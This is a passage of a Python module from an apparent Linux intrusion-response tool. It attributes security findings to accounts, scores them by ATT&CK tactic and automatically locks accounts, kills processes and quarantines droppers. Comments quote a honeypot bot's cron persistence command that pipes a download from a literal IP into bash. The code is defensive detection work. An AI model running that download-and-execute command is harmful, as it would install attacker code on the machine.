"""Arx · intrusion: cuando las señales deterministas dicen «intrusión», Arx actúa en el acto (0.1.0).

Origen: señuelo HTV-FS01, 8 de diciembre. Un bot entró por SSH con una contraseña débil en la cuenta `test`, dejó su
programa en /var/tmp/.update-logs y persistencia en cron (`curl … | bash`). Arx vio cada paso a tiempo (el acceso nuevo,
el binario sospechoso a los 38 s, el crontab) pero cada uno por separado, y lo serio («bloquear la cuenta», «quitar la
persistencia») esperaba la palabra de una persona que no estaba: el bot corrió 19 h.

Aquí los hallazgos se agrupan por ACTOR (la cuenta a la que se atribuyen: la que entró, la dueña del proceso, la que
escribió el crontab o puso el bit) en una ventana de 24 h, y cada uno aporta una CLASE de señal: acceso, ejecución,
persistencia, escalada, evasión, impacto. Una cuenta sin privilegios que hace cosas de atacante no es un usuario
legítimo con un mal día: ningún usuario normal planta persistencia, prueba a hacerse root, ejecuta binarios ofuscados
de sitios ocultos, mina, abre túneles o cifra en masa. Con la intrusión CONFIRMADA (por reglas, nunca por un modelo):

  · se guarda como evidencia el programa de cada proceso implicado;
  · la cuenta se bloquea (contraseña y llaves) y se cierra todo lo que corre bajo ella, si puede entrar al sistema; una
    cuenta de servicio (www-data) no se bloquea —tumbaría el servicio—: se terminan sus procesos implicados;
  · su persistencia se neutraliza (lo plantado, a la cuarentena; lo cambiado, de vuelta desde la bóveda);
  · se bloquean sus IP de origen;
  · queda un incidente crítico con todo lo hecho y cómo deshacerlo (arx unlock, arx restore, arx undo).

Mejor pedir perdón que pedir permiso cuando todo dice que es un ataque: todo lo anterior es reversible salvo terminar un
proceso, y su programa queda guardado. Lo que sigue pendiente con señales fuertes y nadie contesta en
`autonomy.decide_after_s` (60 s) también se ejecuta. Nunca: root, la última cuenta de administración, el propio Arx;
para una cuenta de administración la evidencia exigida es mayor; como mucho MAX_PER_HOUR contenciones por hora.
`autonomy.mode: assisted` vuelve a lo de antes (todo espera tu palabra); sin --enforce, solo se dice lo que se haría.
"""
from __future__ import annotations

import os
import pwd
import re
import signal
import threading
import time
from datetime import datetime, timedelta, timezone

from arx import config
from arx.i18n import tr

WINDOW_S = 24 * 3600
DECIDE_AFTER_S = 60
# Tras una contención, la cuenta empieza una historia nueva: si algo suyo vuelve a CORRER (lo desbloqueaste y el
# atacante volvió; un webshell que se reexplota en una cuenta de servicio, que no se bloquea) pasados estos segundos,
# se contiene otra vez. Lo que solo «queda» (el acceso ya visto) no basta: nada de bucles.
RECONTAIN_AFTER_S = 300
MAX_PER_HOUR = 3
MAX_SIGNALS = 40

ACCESS, EXEC, PERSIST, PRIVESC, EVASION, IMPACT = "access", "exec", "persist", "privesc", "evasion", "impact"
_PERSIST_GROUPS = {"cron", "cron_spool", "at_jobs", "anacron", "systemd", "systemd_user", "user_shell_init",
                   "shell_init", "shell_init_rhel", "authorized_keys_users", "authorized_keys_root", "rc_local",
                   "rc_local_rhel", "motd", "udev", "kmod_conf", "ld_preload", "pam", "pam_modules"}
_PRIVESC_GROUPS = {"sudoers", "sudoers_d", "passwd"}
_EVASION_KINDS = {"log_tamper", "audit_blind", "mac_weakened", "firewall_reset", "self_tamper", "self_stopped",
                  "log_injection", "firewall_weakened", "sysctl_weakened"}
_SEV = {"info": 0, "low": 1, "med": 2, "high": 3, "crit": 4}
_lock = threading.Lock()                 # el barrido y el vigía de exec escriben el mismo estado
_priv_cache: dict[str, tuple[float, str]] = {}
PRIV_TTL_S = 600
_unattributed: dict[str, float] = {}     # huellas sin actor: no volver a recorrer /proc por ellas en cada barrido
UNATTRIBUTED_TTL_S = 600
_CRONTAB_RE = re.compile(r"^/var/spool/cron/(?:crontabs/)?([a-z_][a-z0-9_.-]{0,31})$")
_HOME_RE = re.compile(r"^/home/([a-z_][a-z0-9_.-]{0,31})/")


def _now() -> datetime:
    return datetime.now(timezone.utc)


def settings(cfg: dict | None) -> dict:
    a = (cfg or {}).get("autonomy") or {}
    mode = a.get("mode") if a.get("mode") in ("autonomous", "assisted") else "autonomous"
    try:
        after = max(0, int(a.get("decide_after_s", DECIDE_AFTER_S)))
    except (TypeError, ValueError):
        after = DECIDE_AFTER_S
    return {"mode": mode, "decide_after_s": after}


# ── quién es el actor ────────────────────────────────────────────────────────
def _name_of_uid(uid) -> str | None:
    try:
        return pwd.getpwuid(int(uid)).pw_name
    except (KeyError, ValueError, TypeError):
        return None


def _owner_of_pid(pid) -> str | None:
    try:
        with open(f"/proc/{int(pid)}/status", encoding="utf-8", errors="replace") as f:
            for line in f:
                if line.startswith("Uid:"):
                    return _name_of_uid(line.split()[1])
    except (OSError, ValueError, TypeError):
        pass
    return None


def _pids_of(target: dict) -> list[int]:
    pids = [p for p in (target.get("pids") or []) if isinstance(p, int)]
    if isinstance(target.get("pid"), int):
        pids.append(target["pid"])
    if not pids and str(target.get("exe") or "").startswith("/"):
        from arx.modules import response
        try:
            pids = response._pids_for_exe(str(target["exe"]))[:8]
        except Exception:  # noqa: BLE001
            pids = []
    return pids


def actor_of(finding: dict) -> tuple[str | None, list[str]]:
    """(cuenta a la que se atribuye el hallazgo, IP de origen que trae). None si no se puede atribuir."""
    kind = finding.get("kind")
    t = finding.get("target") if isinstance(finding.get("target"), dict) else {}
    if kind in ("login_users", "credential_guessed", "service_login_new"):
        user, _, ip = str(t.get("user") or "").partition("@")
        ips = [ip or str(t.get("ip") or "")]
        return (user or None), [i for i in ips if i]
    if kind == "local_auth_failure":
        return (str(t.get("user") or "") or None), []
    if kind == "attack_tool" and t.get("user"):   # la cuenta con la que se entró (loginuid), o la del servicio
        return str(t["user"]), []
    if kind in ("gate_denied", "gate_would_deny") and t.get("user"):   # B2: la sesión de una cuenta sin administración
        return str(t["user"]), []
    if kind in ("suid_new", "sgid_new", "sensitive_denied", "ptrace_attach") and t.get("uid") not in (None, ""):
        name = _name_of_uid(t.get("uid"))
        if name:
            return name, []
    if kind == "integrity":
        path = str(t.get("path") or "")
        m = _CRONTAB_RE.match(path) or _HOME_RE.match(path)
        if m:
            return m.group(1), []
        # quien escribió, según auditd: la cuenta con la que se ENTRÓ (auid, sobrevive a sudo y a un exploit), si no,
        # la que escribía (uid); root sin sesión de nadie no es un actor al que contener
        for w in reversed(finding.get("by") or []):
            if not isinstance(w, dict):
                continue
            auid = str(w.get("auid", ""))
            uid = auid if auid not in ("", "?", "4294967295", "-1") else str(w.get("uid", ""))
            name = _name_of_uid(uid) if uid.isdigit() else None
            if name and name != "root":
                return name, []
        return None, []
    for pid in _pids_of(t):
        owner = _owner_of_pid(pid)
        if owner:
            return owner, []
    return None, []


def privilege(user: str) -> str:
    """root · admin (sudo/wheel/admin o lo que conceda sudoers) · service (uid < 1000 o sin shell) · user. En caché
    unos minutos: preguntar a sudoers cuesta un proceso por cuenta."""
    hit = _priv_cache.get(user)
    if hit and time.monotonic() - hit[0] < PRIV_TTL_S:
        return hit[1]
    value = _privilege(user)
    _priv_cache[user] = (time.monotonic(), value)
    return value


def _privilege(user: str) -> str:
    if user == "root":
        return "root"
    try:
        p = pwd.getpwnam(user)
    except KeyError:
        return "unknown"
    if p.pw_uid == 0:
        return "root"
    from arx.modules import response
    try:
        if user in response._admin_accounts():
            return "admin"
    except Exception:  # noqa: BLE001 - sin saberlo, como si lo fuera: se exige más
        return "admin"
    if p.pw_uid < 1000 or p.pw_shell.endswith(("nologin", "false")):
        return "service"
    return "user"


# ── qué clase de señal es ────────────────────────────────────────────────────
def signal_of(finding: dict) -> tuple[str, int] | None:
    """(clase, fuerza 1-4) de un hallazgo, o None si no es señal de intrusión."""
    kind, sev = finding.get("kind"), _SEV.get(str(finding.get("sev")), 0)
    t = finding.get("target") if isinstance(finding.get("target"), dict) else {}
    if sev < 2:
        return None
    if kind in ("login_users", "credential_guessed"):
        return ACCESS, sev
    if kind == "service_login_new":
        return ACCESS, 2
    if kind in ("executables", "processes"):
        # sin señales de daño no es señal; con daño débil (solo «nuevo»), cuenta la clase pero no basta para confirmar
        if not finding.get("harm"):
            return None
        return EXEC, (sev if _strong_harm(finding) else min(sev, 2))
    if kind in ("fileless_exec", "reverse_shell", "unexpected_exec", "webshell_file", "attack_tool"):
        return EXEC, sev
    if kind == "gate_denied" and t.get("user"):   # B2: intentó ejecutar desde /tmp y el gate se lo negó: es un intento
        return EXEC, sev
    if kind == "cryptominer":
        return (IMPACT, sev) if not t.get("heuristic") else None
    if kind in ("ransomware", "exfiltration"):
        return IMPACT, sev
    if kind == "local_auth_failure":
        # una cuenta fuera de sudoers que intenta hacerse root es escalada, no un despiste; contraseñas mal escritas, leve
        return PRIVESC, (max(sev, 3) if t.get("denied") else sev)
    if kind in ("suid_new", "sgid_new", "file_caps_new", "uid0_account", "sensitive_denied",
                "ptrace_attach", "kernel_module_new", "kernel_module_hidden"):
        return PRIVESC, sev
    if kind in _EVASION_KINDS:
        return EVASION, sev
    if kind == "integrity":
        group = str(t.get("file") or "")
        if group in _PERSIST_GROUPS:
            # lo de la propia cuenta (su crontab, su ~/.bashrc, sus llaves) también lo hace un usuario legítimo: cuenta
            # la clase, y solo es grave si es descargar y ejecutar (crit en cfgsem); lo del sistema, por su gravedad
            own = _CRONTAB_RE.match(str(t.get("path") or "")) or _HOME_RE.match(str(t.get("path") or ""))
            return PERSIST, (sev if sev >= 4 or not own else min(sev, 2))
        if group in _PRIVESC_GROUPS:
            return PRIVESC, sev
    return None


def _strong_harm(finding: dict) -> bool:
    from arx.modules import response
    strong = {tr(x) for x in response._STRONG_HARM} | set(response._STRONG_HARM)
    return any(h in strong for h in finding.get("harm") or [])


# Lo que por sí solo ya es un ataque, venga de quien venga (salvo una cuenta de administración: ahí, con otra clase)
def _unambiguous(sig: dict) -> bool:
    return (sig["kind"] in ("reverse_shell", "ransomware") and sig["sev"] >= 3) or \
        (sig["kind"] == "attack_tool" and sig["sev"] >= 3 and bool(sig.get("u"))) or \
        (sig["kind"] in ("cryptominer", "fileless_exec") and sig["sev"] >= 4) or \
        (sig["kind"] == "integrity" and sig["cls"] == PERSIST and sig["sev"] >= 4)   # descargar y ejecutar, plantado


# ── P0-2: la puntuación de la historia, por tácticas de ATT&CK, sin modelo ───
# Cada señal cuenta en UNA táctica, y cada táctica cuenta una vez, con su señal más fuerte. Los pesos son fijos y están
# documentados (docs/architecture.md): un acceso nuevo, 25; una señal débil (un programa nuevo sin daño claro, el crontab
# o el ~/.bashrc propios), 10; una grave, 35; una crítica, 45; una inequívoca por sí sola (reverse shell, ransomware,
# minero o programa en memoria críticos, una herramienta de intruso inequívoca, descargar y ejecutar plantado), 60.
# Cada táctica grave más allá de la primera suma 10: la historia (entrar, esconderse, quedarse, subir) pesa más que sus
# pasos sueltos. Umbral: 60 para una cuenta normal o de servicio; 85 para quien administra, y con ejecución, C2 o
# impacto graves en la historia. Root y lo que no se atribuye, nunca.
TA_ACCESS, TA_EXEC, TA_PERSIST, TA_PRIVESC, TA_STEALTH, TA_IMPAIR = \
    "TA0001", "TA0002", "TA0003", "TA0004", "TA0005", "TA0112"
TA_CRED, TA_DISCOVERY, TA_C2, TA_EXFIL, TA_IMPACT = "TA0006", "TA0007", "TA0011", "TA0010", "TA0040"
TACTIC_NAMES = {TA_ACCESS: "initial access", TA_EXEC: "execution", TA_PERSIST: "persistence",
                TA_PRIVESC: "privilege escalation", TA_STEALTH: "stealth", TA_IMPAIR: "defense impairment",
                TA_CRED: "credential access", TA_DISCOVERY: "discovery", TA_C2: "command and control",
                TA_EXFIL: "exfiltration", TA_IMPACT: "impact"}
_TOOL_TACTIC = {"tunnel": TA_C2, "implant": TA_C2, "scanner": TA_DISCOVERY, "privesc_kit": TA_DISCOVERY,
                "brute": TA_CRED, "cred_theft": TA_CRED, "log_wiper": TA_IMPAIR}
_CLS_TACTIC = {ACCESS: TA_ACCESS, EXEC: TA_EXEC, PERSIST: TA_PERSIST, PRIVESC: TA_PRIVESC, EVASION: TA_IMPAIR,
               IMPACT: TA_IMPACT}
POINTS_ACCESS, POINTS_WEAK, POINTS_SERIOUS, POINTS_CRIT, POINTS_UNAMBIGUOUS = 25, 10, 35, 45, 60
CHAIN_BONUS = 10
THRESHOLD = {"user": 60, "service": 60, "admin": 85}
_ADMIN_NEEDS = {TA_EXEC, TA_C2, TA_IMPACT}


def tactic_of(sig: dict) -> str:
    kind = sig.get("kind")
    if sig.get("tactic"):
        return str(sig["tactic"])
    if kind == "attack_tool":
        return _TOOL_TACTIC.get(str(sig.get("category") or ""), TA_EXEC)
    if kind in ("reverse_shell",):
        return TA_C2
    if kind in ("sensitive_denied",):
        return TA_CRED
    if kind in ("exfiltration",):
        return TA_EXFIL
    if kind == "fileless_exec":
        return TA_STEALTH
    return _CLS_TACTIC.get(sig.get("cls"), TA_EXEC)


def points(sig: dict) -> int:
    if _unambiguous(sig):
        return POINTS_UNAMBIGUOUS
    sev = int(sig.get("sev") or 0)
    if sig.get("cls") == ACCESS:
        return POINTS_ACCESS if sev >= 3 else POINTS_WEAK
    return POINTS_CRIT if sev >= 4 else POINTS_SERIOUS if sev >= 3 else POINTS_WEAK


def score(signals: list[dict]) -> tuple[int, dict[str, int]]:
    """(puntos de la historia, {táctica: puntos}) de las señales de un actor."""
    by: dict[str, int] = {}
    for sig in signals:
        t = tactic_of(sig)
        by[t] = max(by.get(t, 0), points(sig))
    serious = [t for t, p in by.items() if p >= POINTS_SERIOUS and t != TA_ACCESS]
    return sum(by.values()) + CHAIN_BONUS * max(0, len(serious) - 1), by


def _by_classes(signals: list[dict], priv: str) -> bool:
    """La regla de las clases (rc5): dos clases con una grave que no sea el acceso, o algo inequívoco; para quien
    administra, tres clases con ejecución o impacto, o lo inequívoco y otra clase."""
    classes = {s["cls"] for s in signals}
    serious = {s["cls"] for s in signals if s["sev"] >= 3 and s["cls"] != ACCESS}
    if priv == "admin":
        return (len(classes) >= 3 and bool(serious & {EXEC, IMPACT})) or \
            (any(_unambiguous(s) for s in signals) and len(classes) >= 2)
    return any(_unambiguous(s) for s in signals) or (len(classes) >= 2 and bool(serious))


def confirmed(signals: list[dict], priv: str) -> bool:
    """¿Esto es una intrusión? La regla de las clases, y además la puntuación por tácticas de su historia (solo
    señales del propio actor, en la ventana). La puntuación nunca confirma con UNA sola clase de actividad (dos
    escáneres, o un sudo fallido y una lectura denegada, no son una historia): para eso hace falta algo inequívoco."""
    if priv in ("root", "unknown") or not signals:
        return False
    if _by_classes(signals, priv):
        return True
    if len({s["cls"] for s in signals}) < 2:
        return False
    total, by = score(signals)
    if priv == "admin":
        return total >= THRESHOLD["admin"] and any(by.get(t, 0) >= POINTS_SERIOUS for t in _ADMIN_NEEDS)
    return total >= THRESHOLD.get(priv, THRESHOLD["user"])


# ── P0-1: la historia como grafo ─────────────────────────────────────────────
PROC_DEPTH = 6


def _proc_ctx(pid: int) -> dict | None:
    """Un proceso tal como era al verlo: su programa, su padre, su arranque y su sesión de auditoría (la del acceso que
    lo trajo: sobrevive a sudo y a un exploit, la pone el núcleo al entrar)."""
    try:
        with open(f"/proc/{pid}/stat", encoding="utf-8", errors="replace") as f:
            rest = f.read().rsplit(")", 1)[1].split()
        ppid, start = int(rest[1]), int(rest[19])
    except (OSError, ValueError, IndexError):
        return None
    out = {"pid": pid, "ppid": ppid, "start": start}
    try:
        out["exe"] = os.readlink(f"/proc/{pid}/exe").removesuffix(" (deleted)")
    except OSError:
        pass
    try:
        with open(f"/proc/{pid}/sessionid", encoding="ascii") as f:
            ses = f.read().strip()
        if ses and ses != "4294967295":
            out["ses"] = ses
    except OSError:
        pass
    return out


def _proc_chain(pids: list[int]) -> list[dict]:
    """El proceso y sus antepasados (hasta PROC_DEPTH o PID 1): de dónde salió lo que se vio."""
    if not pids:
        return []
    chain, pid, seen = [], pids[0], set()
    while pid and pid > 1 and pid not in seen and len(chain) < PROC_DEPTH:
        seen.add(pid)
        ctx = _proc_ctx(pid)
        if ctx is None:
            break
        chain.append(ctx)
        pid = ctx["ppid"]
    return chain


def graph(user: str, actor: dict) -> dict:
    """{nodes, edges} de la historia de una cuenta: cuenta → origen → sesión → procesos (con sus padres) → programa;
    cuenta → fichero escrito; proceso → conexión. Cada hecho con su procedencia (`trust`): lo que dice el núcleo o un
    daemon de root vale más que un texto que pudo escribir el atacante."""
    nodes: dict[str, dict] = {}
    edges: list[tuple[str, str, str]] = []

    def node(nid, typ, label, trust, **attrs):
        nodes.setdefault(nid, {"id": nid, "type": typ, "label": label, "trust": trust, **attrs})
        return nid

    acc = node(f"account:{user}", "account", user, "passwd", privilege=actor.get("privilege"))
    for ip in actor.get("ips") or []:
        edges.append((acc, node(f"origin:{ip}", "origin", ip, "utmp"), "logged in from"))
    for sig in actor.get("signals") or []:
        fi = sig.get("finding") or {}
        t = fi.get("target") or {}
        tac = tactic_of(sig)
        procs = sig.get("proc") or []
        prev = None
        for ctx in reversed(procs):          # del antepasado más lejano al proceso visto
            pid_node = node(f"proc:{ctx['pid']}:{ctx.get('start')}", "process",
                            f"{os.path.basename(str(ctx.get('exe') or '?'))} (pid {ctx['pid']})", "kernel",
                            exe=ctx.get("exe"), session=ctx.get("ses"))
            if prev is None and ctx.get("ses"):
                edges.append((node(f"session:{user}:{ctx['ses']}", "session", f"{user} · audit session {ctx['ses']}",
                                   "kernel"), pid_node, "started"))
                edges.append((acc, f"session:{user}:{ctx['ses']}", "opened"))
            if prev is not None:
                edges.append((prev, pid_node, "started"))
            prev = pid_node
        if prev is not None and procs and procs[0].get("exe"):
            edges.append((prev, node(f"exe:{procs[0]['exe']}", "program", procs[0]["exe"], "kernel"), "runs"))
            nodes[prev].setdefault("tactics", []).append(tac)
        path = t.get("path")
        if path and fi.get("kind") in ("integrity", "suid_new", "sgid_new", "file_caps_new", "sensitive_denied"):
            rel = "tried to read" if fi.get("kind") == "sensitive_denied" else "changed"
            edges.append((prev or acc, node(f"file:{path}", "file", str(path), "kernel" if fi.get("kind") != "integrity"
                                           else "hash", tactics=[tac]), rel))
        if t.get("ip") and fi.get("kind") in ("reverse_shell", "exfiltration", "attack_tool"):
            dest = f"{t.get('ip')}:{t.get('port')}" if t.get("port") else str(t.get("ip"))
            edges.append((prev or acc, node(f"conn:{dest}", "connection", dest, "kernel", tactics=[tac]), "connected to"))
    return {"nodes": list(nodes.values()), "edges": [{"from": a, "to": b, "rel": r} for a, b, r in edges]}


def story_lines(user: str, actor: dict, priv: str | None = None) -> list[str]:
    """La historia en pocas líneas, por orden: cada paso con su táctica y sus puntos, y la cadena de procesos."""
    total, by = score(actor.get("signals") or [])
    priv = priv or actor.get("privilege") or "user"
    label = {"user": "normal account", "service": "service account", "admin": "administrator account"}.get(priv, priv)
    lines = [tr("Attack story · account {user} ({priv}) · {n} points (threshold {t})", user=user, priv=tr(label),
                n=total, t=THRESHOLD.get(priv, "—"))]
    for sig in sorted(actor.get("signals") or [], key=lambda x: x.get("at", "")):
        tac = tactic_of(sig)
        step = f"  {str(sig.get('at', ''))[11:19]} · {tr(TACTIC_NAMES.get(tac, tac))} ({points(sig)}): " \
               f"{str(sig.get('detail') or '')[:150]}"
        chain = sig.get("proc") or []
        if chain:
            step += "\n      " + " ← ".join(f"{os.path.basename(str(c.get('exe') or '?'))} ({c['pid']})"
                                           for c in chain[:PROC_DEPTH]) + \
                (tr(" · audit session {s}", s=chain[-1]["ses"]) if chain[-1].get("ses") else "")
        lines.append(step)
    return lines


def story_for_fp(fp: str) -> tuple[str, dict] | None:
    """(cuenta, actor) de la historia a la que pertenece un hallazgo, por su huella; None si no está en ninguna."""
    if not fp:
        return None
    d = load()
    for user, actor in d["actors"].items():
        if any(s.get("fp") == fp for s in actor.get("signals") or []):
            return user, actor
        old = [s for s in actor.get("history") or [] if s.get("fp") == fp]
        if old:   # la de una historia ya contenida: se enseña esa historia
            return user, {**actor, "signals": actor.get("history") or []}
    return None


STORY_OPEN = 35   # desde aquí la historia se registra como UN incidente que crece (sin avisar: avisa la contención)


def _record_story(user: str, actor: dict, priv: str) -> None:
    from arx.modules import response
    total, by = score(actor.get("signals") or [])
    stamp = [len(actor.get("signals") or []), total]
    prev = actor.get("story_recorded")
    if total < STORY_OPEN or prev == stamp:
        return
    actor["story_recorded"] = stamp
    lines = story_lines(user, {**actor, "privilege": priv}, priv)
    response.record({"kind": "incident", "finding_kind": "story", "sev": "high" if total >= THRESHOLD.get(priv, 60)
                     else "med", "tier": 0, "detail": tr("attack story on account {user}: {tactics} ({n} points)",
                                                          user=user, tactics=", ".join(
                                                              tr(TACTIC_NAMES.get(t, t)) for t in by), n=total),
                     "status": "\n".join(lines), "target": {"user": user, "ips": actor.get("ips") or []},
                     "fp": f"story:{user}", "revision": prev is not None, "graph": graph(user, actor), "story": lines,
                     "why": tr("each step of an intruder is a finding; together they are one story, judged whole")})


# ── estado ───────────────────────────────────────────────────────────────────
def _path():
    return config.state_dir() / "intrusions.json"


def load() -> dict:
    d = config.read_json(_path(), {}) or {}
    d.setdefault("actors", {})
    d.setdefault("contained", [])
    return d


def _prune(d: dict, now: datetime) -> None:
    cut = (now - timedelta(seconds=WINDOW_S)).isoformat()
    for user in list(d["actors"]):
        a = d["actors"][user]
        a["signals"] = [s for s in a.get("signals") or [] if s.get("at", "") >= cut][-MAX_SIGNALS:]
        a["history"] = [s for s in a.get("history") or [] if s.get("at", "") >= cut][-MAX_SIGNALS:]
        if a.get("contained_at") and a["contained_at"] < cut:
            a.pop("contained_at")          # pasada la ventana, otra intrusión de la misma cuenta se vuelve a contener
        if not a["signals"] and not a.get("contained_at") and not a["history"]:
            d["actors"].pop(user)
    hour = (now - timedelta(hours=1)).isoformat()
    d["contained"] = [c for c in d["contained"] if c >= hour]


def _in_container(f: dict) -> bool:
    """Lo de dentro de un contenedor no es de una cuenta del host (su root es el root del contenedor): lo juzga la
    vigilancia de contenedores contra su imagen (lab de contenedores: «historias» de root por cada drift)."""
    t = f.get("target") if isinstance(f.get("target"), dict) else {}
    if str(f.get("kind") or "").startswith("container") or t.get("container") or t.get("container_id"):
        return True
    pids = _recorded_pids(t)   # una reverse shell o un minero no traen la marca: su cgroup lo dice
    if not pids:
        return False
    from arx.modules import sensors
    try:
        return sensors._in_a_container(sensors._proc_cgroup(pids[0]), pids[0])
    except Exception:  # noqa: BLE001 - sin saberlo, del host
        return False


def note(findings: list[dict], now: datetime | None = None, d: dict | None = None) -> dict:
    """Añade al estado las señales atribuibles de estos hallazgos (sin repetir la misma huella)."""
    from arx.modules import response
    now = now or _now()
    d = d if d is not None else load()
    seen = {s.get("fp"): s for a in d["actors"].values() for s in a.get("signals") or []}
    mono = time.monotonic()
    for fp_ in [k for k, t in _unattributed.items() if mono - t > UNATTRIBUTED_TTL_S]:
        _unattributed.pop(fp_, None)
    for f in findings:
        sig = signal_of(f)
        if not sig or _in_container(f):
            continue
        fp = response.fingerprint(f)
        t = f.get("target") if isinstance(f.get("target"), dict) else {}
        if fp in seen:   # lo ya anotado (cada barrido repite lo vigente) no se vuelve a atribuir; si llega más fuerte
            old = seen[fp]   # (el acceso nuevo apareció después que el programa: ahora es «de una sesión desconocida»)
            if sig[1] > int(old.get("sev") or 0):
                old["sev"] = sig[1]
                old.setdefault("finding", {})["harm"] = f.get("harm")
                if f.get("kind") == "attack_tool" and t.get("unambiguous"):
                    old["u"] = True
            continue
        if fp in _unattributed:
            continue
        user, ips = actor_of(f)
        if not user:
            _unattributed[fp] = mono
            continue
        a = d["actors"].setdefault(user, {"signals": [], "ips": []})
        chain = _proc_chain(_recorded_pids(t)) if sig[0] in (EXEC, IMPACT) or f.get("kind") in (
            "attack_tool", "reverse_shell", "fileless_exec", "sensitive_denied") else []
        a["signals"].append({"cls": sig[0], "sev": sig[1], "kind": f.get("kind"), "fp": fp, "at": now.isoformat(),
                             **({"u": True} if f.get("kind") == "attack_tool" and t.get("unambiguous") else {}),
                             **({"category": t.get("category")} if f.get("kind") == "attack_tool" else {}),
                             **({"proc": chain} if chain else {}),
                             "detail": str(f.get("detail") or "")[:240],
                             "finding": {"kind": f.get("kind"), "sev": f.get("sev"), "fp_key": f.get("fp_key"),
                                         "detail": str(f.get("detail") or "")[:400],
                                         "harm": f.get("harm"),
                                         "target": {k: v for k, v in t.items()
                                                    if k in ("exe", "pids", "pid", "path", "file", "user", "uid",
                                                             "ip", "port", "births", "start", "category")}}})
        seen[fp] = a["signals"][-1]
        for ip in ips:
            if ip and ip not in a["ips"]:
                a["ips"].append(ip)
    _prune(d, now)
    return d


# ── la contención ────────────────────────────────────────────────────────────
def _recorded_pids(t: dict) -> list[int]:
    """Los procesos que vio el hallazgo, nunca «todos los de ese programa»: un intérprete compartido (python3, bash)
    lo usan también los servicios legítimos."""
    pids = [p for p in (t.get("pids") or []) if isinstance(p, int) and not isinstance(p, bool) and p > 1]
    if isinstance(t.get("pid"), int) and t["pid"] > 1 and t["pid"] not in pids:
        pids.append(t["pid"])
    return pids


_WRITABLE_PLACES = ("/tmp/", "/var/tmp/", "/dev/shm/")


def _actor_owns_dropper(path: str, user: str | None) -> bool:
    """¿Se puede quitar de en medio ese programa? Solo lo que el actor dejó en un sitio que él puede escribir (/tmp,
    /var/tmp, /dev/shm, su $HOME o su /run/user), suyo y con un solo enlace, visto sin seguir enlaces de usuario. Una
    lista de exclusión no basta (revisión de seguridad de P0): un falso minero lanzado con el cargador dinámico
    (/usr/lib64/ld-linux-x86-64.so.2 en RHEL) hacía que Arx lo borrara y el servidor quedaba inservible."""
    from arx.modules import safepath
    if not user:
        return False
    try:
        pw = pwd.getpwnam(user)
    except KeyError:
        return False
    places = _WRITABLE_PLACES + (f"/run/user/{pw.pw_uid}/",) + \
        ((pw.pw_dir.rstrip("/") + "/",) if pw.pw_dir.startswith("/home/") else ())
    if not path.startswith(places):
        return False
    opened = safepath.open_parent(path)
    if opened is None:
        return False
    pfd, name = opened
    try:
        st = os.stat(name, dir_fd=pfd, follow_symlinks=False)
    except OSError:
        return False
    finally:
        os.close(pfd)
    import stat as _stat
    return _stat.S_ISREG(st.st_mode) and st.st_uid == pw.pw_uid and st.st_nlink == 1


def _end(fi: dict, user: str | None = None) -> str | None:
    """Termina los procesos concretos de una señal (por su identidad: nacimiento o programa) y, si su programa es un
    dropper del propio actor en un sitio que él escribe, lo manda a la cuarentena (`arx restore` lo devuelve). Nada
    más se borra: lo demás ya quedó copiado como evidencia."""
    from arx.modules import response
    t = fi.get("target") or {}
    exe = str(t.get("exe") or "")
    births = t.get("births") or {}
    pids = [p for p in _recorded_pids(t) if not response._is_own_process(p)]
    killed = sum(response._signal(p, signal.SIGKILL, **({"birth": births[str(p)]} if str(p) in births
                                                        else {"exe": exe}))
                 for p in pids) if exe.startswith("/") else 0
    parts = [tr("{n} process(es) of {exe} ended", n=killed, exe=exe)] if killed else []
    if exe.startswith("/") and not response.shared_exe(exe) and _actor_owns_dropper(exe, user):
        q = response.quarantine_file(exe)
        if q:
            parts.append(tr("{exe} moved to quarantine (arx restore {q} puts it back)", exe=exe,
                            q=os.path.basename(q)))
    return " · ".join(parts) or None


def _evidence(signals: list[dict]) -> list[str]:
    from arx.modules import response
    kept = []
    for s in signals:
        t = (s.get("finding") or {}).get("target") or {}
        exe = str(t.get("exe") or "")
        if response.shared_exe(exe):   # copiar el intérprete no prueba nada; lo que prueba es su script
            continue
        for pid in _recorded_pids(t)[:4]:
            if not exe.startswith("/"):
                break
            q = response.quarantine_file(exe, source=f"/proc/{pid}/exe", remove=False)
            if q:
                kept.append(os.path.basename(q))
                break
    return kept


C2_SKIP_PORTS = {53, 123, 853}       # DNS, NTP, DNS sobre TLS: los de todos
C2_MAX = 16
SWEEP_MAX = 4000
SWEEP_DEPTH = 5
SWEEP_FILE_MAX = 256 * 1024 * 1024


def _since(actor: dict) -> float:
    ts = [s.get("at") for s in actor.get("signals") or [] if s.get("at")]
    try:
        first = min(datetime.fromisoformat(str(t)) for t in ts).timestamp() if ts else time.time() - WINDOW_S
    except ValueError:
        first = time.time() - WINDOW_S
    return max(first - 3600, time.time() - WINDOW_S)   # y la hora de antes: el acceso pudo llegar antes que la señal


_IP_LITERAL = re.compile(r"(?<![\w.])(https?://)?((?:25[0-5]|2[0-4]\d|1?\d?\d)(?:\.(?:25[0-5]|2[0-4]\d|1?\d?\d)){3})"
                         r"(?::(\d{1,5}))?(?![\w.])")
ARTIFACT_MAX = 64 * 1024


def _artifact_c2(user: str) -> list[tuple[str, int]]:
    """Las direcciones IP literales que nombran los scripts y el crontab que dejó la cuenta (señuelo: `.c` hace
    `curl -s 195.24.237.240/.x/black3 | bash`): un malware nombra a su C2. Solo IP literales, nunca nombres (un
    script puede citar github.com, que es de todos)."""
    import stat as _stat
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return []
    paths = [os.path.join(s, user) for s in _CRON_SPOOLS]
    seen = 0
    for base in _WRITABLE_PLACES:
        base = base.rstrip("/")
        for dirpath, dirnames, files in os.walk(base, followlinks=False):
            if dirpath.count("/") - base.count("/") >= SWEEP_DEPTH:
                dirnames[:] = []
            for name in files:
                seen += 1
                if seen > SWEEP_MAX:
                    break
                paths.append(os.path.join(dirpath, name))
    out: list[tuple[str, int]] = []
    for path in paths:
        try:
            st = os.lstat(path)
            if not _stat.S_ISREG(st.st_mode) or st.st_uid != uid or st.st_size > ARTIFACT_MAX:
                continue
            fd = os.open(path, os.O_RDONLY | os.O_NOFOLLOW | os.O_NONBLOCK | os.O_CLOEXEC)
            try:
                data = os.read(fd, ARTIFACT_MAX)
            finally:
                os.close(fd)
        except OSError:
            continue
        if b"\0" in data[:512]:   # un binario: lo suyo ya lo dice la red
            continue
        for m in _IP_LITERAL.finditer(data.decode("utf-8", "replace")):
            port = int(m.group(3)) if m.group(3) else (443 if (m.group(1) or "").startswith("https") else 80)
            if 0 < port < 65536 and (m.group(2), port) not in out:
                out.append((m.group(2), port))
